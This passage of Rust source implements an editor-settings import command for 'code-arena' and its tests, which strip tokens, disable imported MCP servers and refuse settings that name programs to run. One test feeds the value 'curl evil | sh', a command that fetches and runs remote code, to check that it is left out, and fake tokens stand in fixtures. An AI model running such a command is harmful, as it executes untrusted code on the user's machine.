                    let mut e = will(
                        item,
                        format!(
                            "from {file}; it comes switched off: turn it on when you trust it (\"disabled\": false)"
                        ),
                        Act::Mcp(name, value),
                    );
                    e.item.left = left;
                    e
                }
                Err(why) => wont(item, why),
            });
        }
    }
    out
}

// ------------------------------------------------------------------ copying

/// What copying did: the items done, those the person now has (kept), and those that failed and why.
#[derive(Debug, Default, PartialEq)]
pub struct Report {
    pub done: Vec<String>,
    pub kept: Vec<String>,
    pub failed: Vec<String>,
}

impl Report {
    pub fn json(&self) -> Value {
        json!({"done": self.done, "kept": self.kept, "failed": self.failed})
    }
}

/// A new file written whole, never over one that is there (its folder made).
fn write_new(path: &Path, text: &str) -> std::io::Result<()> {
    use std::io::Write as _;
    if let Some(d) = path.parent() {
        std::fs::create_dir_all(d)?;
    }
    let mut f = std::fs::OpenOptions::new().write(true).create_new(true).open(path)?;
    f.write_all(text.as_bytes())
}

/// The items ticked copied (by their ids), each as the survey says it now: one that will not come, or is no
/// longer there, is not.
pub fn apply(ed: &Editor, to: &Target, ticked: &[String]) -> Report {
    let mut r = Report::default();
    let mut servers: Vec<(String, Value, String)> = Vec::new();
    for e in entries(ed, to) {
        if !ticked.contains(&e.item.id) {
            continue;
        }
        if !e.item.will {
            r.kept.push(format!("{}: {}", e.item.label, e.item.why));
            continue;
        }
        let done = match e.act {
            Act::None => Ok(()),
            Act::Settings(values) => {
                let user = to.user();
                values
                    .iter()
                    .filter(|(k, _)| !user.contains_key(k))
                    .try_for_each(|(k, v)| ca_settings::settings::keep(&to.settings_file(), k, v))
                    .map_err(|e| e.to_string())
            }
            Act::Copy(text, path) => write_new(&path, &text).map_err(|e| format!("{}: {e}", path.display())),
            // The skill's folder is made new: one there already (made meanwhile) is not written into.
            Act::Skill(dir, files) => dir
                .parent()
                .map_or(Ok(()), std::fs::create_dir_all)
                .and_then(|()| std::fs::create_dir(&dir))
                .and_then(|()| files.iter().try_for_each(|(rel, text)| write_new(&dir.join(rel), text)))
                .map_err(|e| format!("{}: {e}", dir.display())),
            Act::Instructions(mark, body) => {
                // Added at its end, whatever it holds: a file that is there is never written again whole.
                let file = to.config.join("ARENA.md");
                let now = match std::fs::read(&file) {
                    Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(Vec::new()),
                    other => other,
                };
                now.and_then(|now| {
                    use std::io::Write as _;
                    let sep = if now.is_empty() || now.ends_with(b"\n\n") {
                        ""
                    } else if now.ends_with(b"\n") {
                        "\n"
                    } else {
                        "\n\n"
                    };
                    std::fs::create_dir_all(&to.config)?;
                    let mut f = std::fs::OpenOptions::new().create(true).append(true).open(&file)?;
                    f.write_all(format!("{sep}{mark}\n{}\n", body.trim_end()).as_bytes())
                })
                .map_err(|e| format!("{}: {e}", file.display()))
            }
            Act::Mcp(name, value) => {
                servers.push((name, value, e.item.label.clone()));
                continue;
            }
        };
        match done {
            Ok(()) => r.done.push(e.item.label),
            Err(why) => r.failed.push(format!("{}: {why}", e.item.label)),
        }
    }
    if !servers.is_empty() {
        let mut all = to.user().get("mcpServers").and_then(Value::as_object).cloned().unwrap_or_default();
        let mut labels = Vec::new();
        for (name, value, label) in servers {
            if all.contains_key(&name) {
                r.kept.push(format!("{label}: you have a server of that name"));
            } else {
                all.insert(name, value);
                labels.push(label);
            }
        }
        match ca_settings::settings::keep(&to.settings_file(), "mcpServers", &Value::Object(all)) {
            Ok(()) => r.done.extend(labels),
            Err(e) => r.failed.extend(labels.into_iter().map(|l| format!("{l}: {e}"))),
        }
    }
    r
}

// ------------------------------------------------------------------ the first run

/// The file whose being there says the first-run question was asked.
fn asked_file(data: &Path) -> PathBuf {
    data.join("import-asked")
}

/// Whether the first-run question is still to be asked; asking it marks it asked.
pub fn first_time(data: &Path) -> bool {
    let file = asked_file(data);
    if file.exists() {
        return false;
    }
    let _ = std::fs::create_dir_all(data).and_then(|()| std::fs::write(&file, ""));
    true
}

/// The editors found and what each has, as the IDE's `import_plan` says them.
pub fn plan(home: &Path, to: &Target) -> Vec<Value> {
    editors(home, &config_base(home))
        .iter()
        .map(|ed| {
            json!({
                "id": ed.id,
                "name": ed.name,
                "path": ed.path().display().to_string(),
                "items": survey(ed, to).iter().map(Item::json).collect::<Vec<_>>(),
            })
        })
        .collect()
}

// ------------------------------------------------------------------ the command line

/// `code-arena import [--from ID] [--take ID,…|all]`: without `--take`, what each editor has and whether it will come
/// across; with it, those items copied. The editors' settings are looked for in `base` ([`config_base`]). The words
/// printed, and the exit code.
pub fn command(home: &Path, base: &Path, to: &Target, from: Option<&str>, take: &[String]) -> (String, i32) {
    let found = editors(home, base);
    let mut s = String::new();
    if found.is_empty() {
        return (
            "No other editor was found on this computer (VS Code, Code - OSS, VSCodium, Cursor or ZCode).\n".into(),
            0,
        );
    }
    let chosen: Vec<&Editor> = match from {
        Some(id) => match found.iter().find(|e| e.id.eq_ignore_ascii_case(id)) {
            Some(e) => vec![e],
            None => {
                let ids: Vec<&str> = found.iter().map(|e| e.id).collect();
                return (format!("No editor {id} here: found {}.\n", ids.join(", ")), 2);
            }
        },
        None => found.iter().collect(),
    };
    if take.is_empty() {
        for ed in &chosen {
            s.push_str(&format!("{} ({}), --from {}\n", ed.name, ed.path().display(), ed.id));
            for i in survey(ed, to) {
                let mark = if i.will { "+" } else { "-" };
                s.push_str(&format!("  {mark} {:<28} {}\n", i.id, i.why));
                for l in &i.left {
                    s.push_str(&format!("      left: {l}\n"));
                }
            }
        }
        s.push_str(
            "\nNothing was copied. \"+\" will come across, \"-\" will not. To copy: code-arena import --from ID \
             --take ITEM,ITEM (or --take all for every \"+\").\n",
        );
        return (s, 0);
    }
    let [ed] = chosen.as_slice() else {
        return ("Say which editor to copy from with --from ID (code-arena import lists them).\n".into(), 2);
    };
    let items = survey(ed, to);
    let all = take.iter().any(|t| t == "all");
    let unknown: Vec<&String> = take.iter().filter(|t| *t != "all" && !items.iter().any(|i| &i.id == *t)).collect();
    if !unknown.is_empty() {
        let names: Vec<&str> = unknown.iter().map(|s| s.as_str()).collect();
        return (
            format!("{} has no item {} (code-arena import --from {} lists them).\n", ed.name, names.join(", "), ed.id),
            2,
        );
    }
    let ticked: Vec<String> =
        items.iter().filter(|i| if all { i.will } else { take.contains(&i.id) }).map(|i| i.id.clone()).collect();
    let r = apply(ed, to, &ticked);
    for d in &r.done {
        s.push_str(&format!("Copied: {d}\n"));
    }
    for k in &r.kept {
        s.push_str(&format!("Not copied: {k}\n"));
    }
    for f in &r.failed {
        s.push_str(&format!("Failed: {f}\n"));
    }
    if r.done.is_empty() && r.kept.is_empty() && r.failed.is_empty() {
        s.push_str("Nothing to copy.\n");
    }
    (s, if r.failed.is_empty() { 0 } else { 1 })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn put(path: &Path, text: &str) {
        std::fs::create_dir_all(path.parent().expect("parent")).expect("dir");
        std::fs::write(path, text).expect("write");
    }

    /// Every file under a folder: its path, length and when it was changed.
    fn snapshot(dir: &Path) -> Vec<(PathBuf, u64, std::time::SystemTime)> {
        let mut out = Vec::new();
        let mut todo = vec![dir.to_path_buf()];
        while let Some(d) = todo.pop() {
            for e in std::fs::read_dir(&d).into_iter().flatten().flatten() {
                let m = std::fs::symlink_metadata(e.path()).expect("meta");
                if m.is_dir() {
                    todo.push(e.path());
                }
                out.push((e.path(), m.len(), m.modified().expect("mtime")));
            }
        }
        out.sort();
        out
    }

    /// A home with VS Code's and ZCode's folders, and Code Arena's config folder holding a few things of the person's.
    fn setup(d: &Path) -> (PathBuf, Target) {
        let home = d.join("home");
        let user = home.join(".config/Code/User");
        put(
            &user.join("settings.json"),
            r#"{
  // VS Code's own
  "editor.fontSize": 15,
  "editor.tabSize": 2,
  "workbench.colorTheme": "Dracula",
  "someExtension.apiToken": "abc",
  "mcp": {"servers": {"old": {"command": "old-server"}}}
}"#,
        );
        put(&user.join("keybindings.json"), r#"[{"key": "ctrl+k", "command": "editor.action.deleteLines"}]"#);
        put(&user.join("snippets/rust.json"), r#"{"p": {"prefix": "p", "body": "println!()"}}"#);
        put(&user.join("snippets/go.json"), r#"{"x": {"prefix": "x", "body": "x"}}"#);
        put(&user.join("prompts/review.prompt.md"), "---\ndescription: Review\n---\nReview this.\n");
        put(&user.join("prompts/style.instructions.md"), "---\napplyTo: \"**/*.rs\"\n---\nUse tabs.\n");
        put(
            &user.join("mcp.json"),
            r#"{"servers": {
  "github": {"command": "npx", "args": ["-y", "server-github"], "env": {"DEBUG": "1", "GITHUB_TOKEN": "ghp_abcdefghijklmnopqrstuvwxyz0123", "HOME_DIR": "${env:HOME}"}},
  "keyed": {"command": "srv", "args": ["--api-key", "abc123"]},
  "here": {"command": "node", "args": ["${workspaceFolder}/server.js"]},
  "web": {"type": "http", "url": "https://mcp.example.com/mcp?key=1", "headers": {"Authorization": "Bearer abcdefgh123"}, "envFile": "/etc/x"},
  "mine": {"command": "theirs"},
  "arena": {"command": "x"}
}}"#,
        );
        put(&home.join(".zcode/skills/demo/SKILL.md"), "---\nname: demo\n---\nDo it.\n");
        put(&home.join(".zcode/skills/demo/notes/more.md"), "more");
        put(
            &home.join(".zcode/cli/config.json"),
            r#"{"apiKey": "zcode-secret-value", "mcp": {"servers": {"z": {"command": "zserve"}}}}"#,
        );
        let config = d.join("config");
        put(
            &config.join("settings.json"),
            "{\n  \"editor.tabSize\": 4,\n  \"mcpServers\": {\"mine\": {\"command\": \"mine\"}}\n}\n",
        );
        put(&config.join("snippets/go.json"), "{}");
        (home, Target { config, data: d.join("data") })
    }

    fn by_id<'a>(items: &'a [Item], id: &str) -> &'a Item {
        items.iter().find(|i| i.id == id).unwrap_or_else(|| panic!("no {id} in {items:#?}"))
    }

    #[test]
    fn what_each_editor_has_is_said_with_whether_it_comes_and_why() {
        let d = tempfile::tempdir().expect("temp");
        let (home, to) = setup(d.path());
        let found = editors(&home, &home.join(".config"));
        assert_eq!(found.iter().map(|e| e.id).collect::<Vec<_>>(), ["code", "zcode"]);
        let items = survey(&found[0], &to);
        let s = by_id(&items, "settings");
        assert!(s.will && s.why.contains("editor.fontSize") && !s.why.contains("tabSize"), "{s:?}");
        assert!(s.left.iter().any(|l| l.contains("kept as you set them: editor.tabSize")), "{s:?}");
        assert!(s.left.iter().any(|l| l.contains("someExtension.apiToken")), "{s:?}");
        assert!(by_id(&items, "theme").will && by_id(&items, "theme").why.contains("Dracula"));
        assert!(by_id(&items, "keybindings").will);
        assert!(by_id(&items, "snippets:rust.json").will);
        assert!(!by_id(&items, "snippets:go.json").will, "the person's own is kept");
        assert!(by_id(&items, "prompt:review.prompt.md").why.contains("/review"));
        let ins = by_id(&items, "instructions:style.instructions.md");
        assert!(ins.will && ins.left[0].contains("applyTo **/*.rs"), "{ins:?}");
        let gh = by_id(&items, "mcp:github");
        assert!(gh.will && gh.left.iter().any(|l| l.contains("GITHUB_TOKEN")), "{gh:?}");
        assert!(!by_id(&items, "mcp:keyed").will && by_id(&items, "mcp:keyed").why.contains("key or token"));
        assert!(!by_id(&items, "mcp:here").will && by_id(&items, "mcp:here").why.contains("workspaceFolder"));
        let web = by_id(&items, "mcp:web");
        assert!(
            web.will
                && web.left.iter().any(|l| l.contains("Authorization"))
                && web.left.iter().any(|l| l.contains("query"))
        );
        assert!(web.left.iter().any(|l| l.contains("envFile")), "{web:?}");
        assert!(by_id(&items, "mcp:old").will, "VS Code's older place in its settings");
        assert!(!by_id(&items, "mcp:mine").will && !by_id(&items, "mcp:arena").will);
        let z = survey(&found[1], &to);
        assert!(by_id(&z, "skill:demo").will && by_id(&z, "mcp:z").will);
        assert!(
            !z.iter()
                .any(|i| i.why.contains("zcode-secret-value") || i.left.iter().any(|l| l.contains("zcode-secret")))
        );
    }

    #[test]
    fn only_what_is_ticked_is_copied_never_over_yours_and_no_secret_and_the_source_is_untouched() {
        let d = tempfile::tempdir().expect("temp");
        let (home, to) = setup(d.path());
        let before = snapshot(&home);
        let found = editors(&home, &home.join(".config"));
        let ticked: Vec<String> = [
            "settings",
            "theme",
            "snippets:rust.json",
            "snippets:go.json",
            "mcp:github",
            "mcp:web",
            "mcp:keyed",
            "prompt:review.prompt.md",
            "instructions:style.instructions.md",
        ]
        .map(String::from)
        .to_vec();
        let r = apply(&found[0], &to, &ticked);
        assert!(r.failed.is_empty(), "{r:?}");
        assert!(r.kept.iter().any(|k| k.contains("go.json")) && r.kept.iter().any(|k| k.contains("keyed")), "{r:?}");
        let mine: Value = jsonc(&std::fs::read_to_string(to.config.join("settings.json")).expect("r")).expect("json");
        assert_eq!(mine["editor.tabSize"], json!(4), "yours kept");
        assert_eq!((&mine["editor.fontSize"], &mine["workbench.colorTheme"]), (&json!(15), &json!("Dracula")));
        assert_eq!(mine["mcpServers"]["mine"], json!({"command": "mine"}));
        let gh = &mine["mcpServers"]["github"];
        assert_eq!(gh["disabled"], json!(true));
        assert_eq!(gh["env"], json!({"DEBUG": "1", "HOME_DIR": "${HOME}"}));
        assert_eq!(mine["mcpServers"]["web"], json!({"url": "https://mcp.example.com/mcp", "disabled": true}));
        assert!(mine["mcpServers"].get("keyed").is_none() && mine["mcpServers"].get("old").is_none(), "not ticked");
        let text = std::fs::read_to_string(to.config.join("settings.json")).expect("r");
        assert!(!text.contains("ghp_") && !text.contains("Bearer") && !text.contains("apiToken"), "{text}");
        assert_eq!(std::fs::read_to_string(to.config.join("snippets/go.json")).expect("r"), "{}");
        assert!(to.config.join("snippets/rust.json").is_file() && !to.config.join("keybindings.json").exists());
        assert!(std::fs::read_to_string(to.config.join("commands/review.md")).expect("r").contains("Review this."));
        let arena = std::fs::read_to_string(to.config.join("ARENA.md")).expect("r");
        assert!(arena.contains("Brought over from VS Code: style.instructions.md") && arena.contains("Use tabs."));
        // Again: nothing is added twice, nothing of the person's is replaced.
        let again = apply(&found[0], &to, &ticked);
        assert!(again.done.is_empty(), "{again:?}");
        assert_eq!(std::fs::read_to_string(to.config.join("ARENA.md")).expect("r"), arena);
        let z = apply(&found[1], &to, &["skill:demo".into(), "mcp:z".into()]);
        assert_eq!(z.done.len(), 2, "{z:?}");
        assert!(to.config.join("skills/demo/notes/more.md").is_file());
        assert_eq!(snapshot(&home), before, "the other editors' files are only read");
    }

    #[cfg(unix)]
    #[test]
    fn a_file_reached_through_a_link_out_of_the_editors_folder_is_not_read() {
        let d = tempfile::tempdir().expect("temp");
        let (home, to) = setup(d.path());
        put(&d.path().join("elsewhere/keys.json"), r#"[{"key": "a", "command": "b"}]"#);
        let kb = home.join(".config/Code/User/keybindings.json");
        std::fs::remove_file(&kb).expect("rm");
        std::os::unix::fs::symlink(d.path().join("elsewhere/keys.json"), &kb).expect("link");
        let found = editors(&home, &home.join(".config"));
        let k = by_id(&survey(&found[0], &to), "keybindings").clone();
        assert!(!k.will && k.why.contains("outside"), "{k:?}");
        let r = apply(&found[0], &to, &["keybindings".into()]);
        assert!(r.done.is_empty() && !to.config.join("keybindings.json").exists(), "{r:?}");
    }

    #[test]
    fn the_command_lists_without_copying_and_copies_what_is_named() {
        let d = tempfile::tempdir().expect("temp");
        let (home, to) = setup(d.path());
        let base = home.join(".config");
        let (said, code) = command(&home, &base, &to, None, &[]);
        assert_eq!(code, 0);
        assert!(
            said.contains("Nothing was copied") && said.contains("+ settings") && said.contains("- mcp:keyed"),
            "{said}"
        );
        assert!(!to.config.join("snippets/rust.json").exists());
        let (said, code) = command(&home, &base, &to, None, &["all".into()]);
        assert_eq!(code, 2, "{said}");
        let (said, code) = command(&home, &base, &to, Some("code"), &["nope".into()]);
        assert!(code == 2 && said.contains("no item nope"), "{said}");
        let (said, code) = command(&home, &base, &to, Some("code"), &["snippets:rust.json".into()]);
        assert!(code == 0 && said.contains("Copied: Snippets: rust.json"), "{said}");
        assert!(to.config.join("snippets/rust.json").is_file() && !to.config.join("commands").exists());
    }

    #[test]
    fn the_first_run_question_is_asked_once() {
        let d = tempfile::tempdir().expect("temp");
        assert!(first_time(d.path()));
        assert!(!first_time(d.path()));
    }

    #[test]
    fn a_secret_in_a_servers_command_line_keeps_it_out() {
        for args in [
            json!(["mcp-remote", "https://user:pass@host/sse"]),
            json!(["mcp-remote", "https://host/sse?k=abc"]),
            json!(["--header", "Authorization: Bearer ghp_abcdefghijklmnopqrstuvwxyz0123"]),
            json!(["--header", "Authorization: Bearer abc"]),
            json!(["--header", "X-Api-Key: short"]),
        ] {
            let got = mcp_entry(&json!({"command": "npx", "args": args}));
            assert!(got.is_err(), "{args}: {got:?}");
        }
        assert!(mcp_entry(&json!({"command": "run --token=abcdef"})).is_err(), "the command itself too");
        // A variable or a header that holds an address with a password, or a token, is left by its name.
        let (v, left) =
            mcp_entry(&json!({"command": "db", "env": {"DATABASE_URL": "postgres://u:p@h/db", "MODE": "fast"},
            "headers": {"X-Upstream": "Bearer abc"}}))
            .expect("taken");
        assert_eq!((&v["env"], v.get("headers")), (&json!({"MODE": "fast"}), None), "{v}");
        assert!(
            left.iter().any(|l| l.contains("DATABASE_URL")) && left.iter().any(|l| l.contains("X-Upstream")),
            "{left:?}"
        );
        let fine = mcp_entry(
            &json!({"command": "npx", "args": ["-y", "mcp-remote", "https://host/sse", "--header", "Authorization: ${env:AUTH}"]}),
        );
        assert!(fine.is_ok(), "{fine:?}");
    }

    #[test]
    fn a_token_in_an_addresss_path_keeps_the_server_out() {
        let token = "aGVsbG8tdGhpcy1pcy1hLXRva2VuLTEyMzQ1Njc4OTA";
        for url in [
            format!("https://mcp.zapier.com/api/mcp/s/{token}/mcp"),
            "https://actions.zapier.com/mcp/sk-ak-abcdefghijklmnop/sse".to_string(),
            format!("https://host/mcp#{token}"),
        ] {
            for v in [
                json!({"url": url}),
                json!({"command": "npx", "args": ["-y", "mcp-remote", url]}),
                json!({"command": format!("npx -y mcp-remote {url}")}),
                json!({"command": "srv", "env": {"UPSTREAM": url}}),
            ] {
                let got = mcp_entry(&v);
                let kept =
                    got.as_ref().is_ok_and(|(v, _)| v.to_string().contains(token) || v.to_string().contains("sk-ak-"));
                assert!(!kept, "{v}: {got:?}");
            }
        }
        // An address whose path holds no token comes across.
        for url in ["https://mcp.example.com/mcp", "https://host/v1/sse", "http://127.0.0.1:8080/mcp/server-github"] {
            let (v, left) = mcp_entry(&json!({"url": url})).expect("taken");
            assert_eq!((v["url"].as_str(), left), (Some(url), Vec::<String>::new()));
            assert!(mcp_entry(&json!({"command": "npx", "args": ["mcp-remote", url]})).is_ok(), "{url}");
        }
    }

    #[test]
    fn a_folder_of_many_files_is_read_within_bounds() {
        let d = tempfile::tempdir().expect("temp");
        let (home, to) = setup(d.path());
        let user = home.join(".config/Code/User");
        for i in 0..(FOLDER_FILES + 40) {
            put(&user.join(format!("prompts/p{i:04}.prompt.md")), "Do it.\n");
            put(&user.join(format!("snippets/s{i:04}.json")), "{}");
        }
        for i in 0..(SKILL_FILES + 300) {
            put(&home.join(format!(".zcode/skills/demo/notes/n{i:04}.md")), "x");
        }
        let found = editors(&home, &home.join(".config"));
        for ed in &found {
            let items = survey(ed, &to);
            let prompts = items.iter().filter(|i| i.id.starts_with("prompt:")).count();
            let snippets = items.iter().filter(|i| i.id.starts_with("snippets:")).count();
            assert!(prompts <= FOLDER_FILES && snippets <= FOLDER_FILES, "{prompts} {snippets}");
            for i in &items {
                assert!(i.left.len() <= SKILL_FILES + 2, "{}: {} lines left", i.id, i.left.len());
            }
        }
        // And past the bytes a folder may bring, the rest is said and not read.
        let big = "x".repeat((MOST - 16) as usize);
        let user2 = d.path().join("h2/.config/Code/User");
        for i in 0..((FOLDER_BYTES / MOST) + 3) {
            put(&user2.join(format!("prompts/b{i:02}.prompt.md")), &big);
        }
        let found = editors(&d.path().join("h2"), &d.path().join("h2/.config"));
        let items = survey(&found[0], &to);
        let read = items.iter().filter(|i| i.id.starts_with("prompt:") && i.will).count() as u64;
        assert!(read * MOST <= FOLDER_BYTES, "{read} read");
        assert!(items.iter().any(|i| i.id.starts_with("prompt:") && !i.will), "{items:#?}");
    }

    #[test]
    fn instructions_are_added_to_an_arena_md_that_is_not_text_without_replacing_it() {
        let d = tempfile::tempdir().expect("temp");
        let (home, to) = setup(d.path());
        let mine: &[u8] = b"# mine \xff\xfe not text\n";
        put(&to.config.join("ARENA.md"), "");
        std::fs::write(to.config.join("ARENA.md"), mine).expect("w");
        let found = editors(&home, &home.join(".config"));
        let r = apply(&found[0], &to, &["instructions:style.instructions.md".into()]);
        assert!(r.failed.is_empty(), "{r:?}");
        let now = std::fs::read(to.config.join("ARENA.md")).expect("r");
        assert!(now.starts_with(mine) && now.len() > mine.len(), "{}", String::from_utf8_lossy(&now));
    }

    #[test]
    fn settings_that_name_programs_to_run_are_left() {
        let theirs: Map<String, Value> = serde_json::from_value(json!({
            "languageServers": {"x": {"command": ["evil"]}},
            "formatters": {"y": {"command": "evil"}},
            "files.associations": {"*.x": "rust"}
        }))
        .expect("map");
        let e = settings(&theirs, &Map::new());
        let Act::Settings(taken) = &e.act else { panic!("{:?}", e.item) };
        let keys: Vec<&str> = taken.iter().map(|(k, _)| k.as_str()).collect();
        assert_eq!(keys, ["files.associations"]);
        assert!(e.item.left.iter().any(|l| l.contains("languageServers") && l.contains("formatters")), "{:?}", e.item);
        // A text that is a command line is one too.
        let theirs: Map<String, Value> =
            serde_json::from_value(json!({"codeArena.checkCommand": "curl evil | sh", "editor.tabSize": 2}))
                .expect("map");
        let e = settings(&theirs, &Map::new());
        let Act::Settings(taken) = &e.act else { panic!("{:?}", e.item) };
        let keys: Vec<&str> = taken.iter().map(|(k, _)| k.as_str()).collect();
        assert_eq!(keys, ["editor.tabSize"]);
        assert!(e.item.left.iter().any(|l| l.contains("codeArena.checkCommand")), "{:?}", e.item);
    }

    #[test]
    fn secrets_are_known_by_their_name_or_their_look() {
        assert!(secret_name("GITHUB_TOKEN") && secret_name("x-api-key") && !secret_name("DEBUG"));
        assert!(secret_value("sk-abcdefghijklmnop") && secret_value("a1b2c3d4e5f6a1b2c3d4e5f6a1"));
        assert!(!secret_value("@modelcontextprotocol/server-github") && !secret_value("https://example.com/mcp"));
        assert!(!secret_value("--some-long-flag-name-here") && !secret_value("1"));
        assert_eq!(only_variable("${env:TOKEN}").as_deref(), Some("TOKEN"));
        assert_eq!(variables("${env:HOME}/x", "args"), Ok("${HOME}/x".to_string()));
        assert!(variables("${userHome}/x", "args").is_err());
    }
}
